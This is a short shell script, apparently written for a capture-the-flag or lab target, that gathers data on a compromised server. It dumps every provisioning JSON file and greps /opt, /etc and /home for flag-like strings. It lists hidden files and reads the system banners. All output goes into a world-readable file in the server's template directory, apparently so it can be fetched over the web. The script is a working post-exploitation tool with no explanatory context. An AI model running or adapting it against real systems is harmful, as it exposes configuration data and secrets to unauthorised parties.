#!/bin/sh
OUT=/opt/out/instance/server/default/conf/template/clfS.out
exec > $OUT 2>&1
chmod 644 $OUT
echo "RUN $(date +%s)"
echo "=== all provision files ==="
for f in /opt/staging/instance/provision/*.json; do
  echo "=== $f ($(stat -c%s $f) bytes) ==="
  cat $f
  echo
done
echo
echo "=== search all /opt for alternative flag formats ==="
grep -rhoE "[A-Z]{2,5}\{[A-Z0-9_-]{6,80}\}" /opt /etc /home 2>/dev/null | sort -u | head -20
echo
echo "=== hidden files in /opt ==="
find /opt -name ".*" 2>/dev/null | head -10
echo
echo "=== motd + banner ==="
cat /etc/motd /etc/issue /opt/staging/motd 2>&1
